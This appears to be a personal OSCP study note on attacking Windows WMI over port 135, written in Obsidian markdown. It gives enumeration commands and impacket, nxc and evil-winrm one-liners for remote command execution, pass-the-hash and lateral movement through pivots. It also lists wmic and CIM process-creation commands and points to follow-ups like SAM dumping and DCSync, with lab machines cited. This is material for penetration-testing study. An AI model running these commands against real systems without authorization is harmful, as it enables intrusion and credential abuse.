# WMI — 135

## Goal

Remote command execution and lateral movement with valid credentials. Admin rights are needed to create processes.

## Enumeration

### Footprinting

```shell
nmap <ip> -p 135 -sC -sV            # msrpc, Windows version
nmap <ip> -p 135 --script msrpc-enum
nxc smb <ip> -u <user> -p <pass>    # confirm creds and admin rights
```

> WMI runs over DCOM/RPC: 135 plus a dynamic high port must be reachable.

## Interact

```shell
# impacket — semi-interactive shell
impacket-wmiexec <domain>/<user>:<pass>@<ip>
nxc wmi <ip> -u <user> -p <pass> -x "whoami"

# single command
impacket-wmiexec <user>:<pass>@<ip> "hostname"
nxc wmi <ip> -u <user> -p <pass> -x "hostname"

# pass the hash
impacket-wmiexec -hashes :<nthash> <domain>/<user>@<ip>
nxc wmi <ip> -u <user> -H <nthash> -x "whoami"

# through a pivot
proxychains impacket-wmiexec <user>@<ip>
proxychains nxc wmi <ip> -u <user> -p <pass> -x "whoami"

# interactive shell (WinRM)
evil-winrm -i <ip> -u <user> -p <pass>

# SMB fallback
impacket-psexec <domain>/<user>:<pass>@<ip>

# Task Scheduler
impacket-atexec <domain>/<user>:<pass>@<ip> "whoami"
```

> `nxc wmi` needs 135 plus the dynamic RPC ports, same as `wmiexec`. If those are filtered, switch to WinRM (5985) or SMB (445).

## Attacks

Full list with commands: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/135 WMI/WMI Attacks|WMI Attacks]].

| # | Attack | Dedicated note |
|---|--------|----------------|
| 1 | Remote command execution | — |
| 2 | Pass the Hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| 3 | Lateral movement | [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Remote Execution\|SMB Remote Execution]] |
| 4 | From Windows (native) | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI\|AD WMI]] |

## Dangerous Settings

```shell
# WMI is enabled by default on Windows
# Remote access requires admin rights and the firewall to allow 135 + RPC
```

## From Windows

```powershell
wmic /node:<target-ip> /user:<user> /password:<password> process call create "<payload>"
```

```powershell
$options = New-CimSessionOption -Protocol DCOM
$session = New-CimSession -ComputerName <target-ip> -Credential $credential -SessionOption $options
Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = $command}
```

## Next

| Finding | Go to |
| --- | --- |
| Admin creds / hash | SAM dump, then Pass the Hash |
| 135 filtered | WinRM (5985) or SMB (445) |
| Domain admin | [[DCSync\|DCSync]] |

## Seen in

- **FILES02** (Challenge Lab 1 - MedTech) — lateral movement from WEB02 through the pivot. [[OSCP/Challange Labs/Challange 1 - MedTech/Information Gathering/External/192.168.X.121 WEB02/Lateral Movement|Lateral Movement]]

  ```shell
  proxychains impacket-wmiexec <user>@<ip>
  ```

- **WEB02** (Challenge Lab 2 - Relia) — 135/tcp `msrpc` plus dynamic RPC ports, WMI reachable. [[OSCP/Challange Labs/Challange 2 - Relia/Penetration Test/External/192.168.X.247 WEB02/Recon/Port Scan|Port Scan]]

  ```shell
  nmap <ip> -p 135 -sV -sC
  ```

- **EXTERNAL** (Challenge Lab 2 - Relia) — 135/tcp `msrpc` plus dynamic RPC ports. [[OSCP/Challange Labs/Challange 2 - Relia/Penetration Test/External/192.168.X.248 EXTERNAL/Recon/Port Scan|Port Scan]]

  ```shell
  nmap <ip> -p 135 -sV -sC
  ```
